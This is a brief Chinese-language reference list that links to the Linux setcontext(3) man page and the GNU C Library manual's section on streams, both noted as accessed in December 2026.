- [`setcontext(3)` 手册](https://man7.org/linux/man-pages/man3/setcontext.3.html) — 访问于 2026-12-14
- [GNU C Library：Streams](https://www.gnu.org/software/libc/manual/html_node/Streams.html) — 访问于 2026-12-14
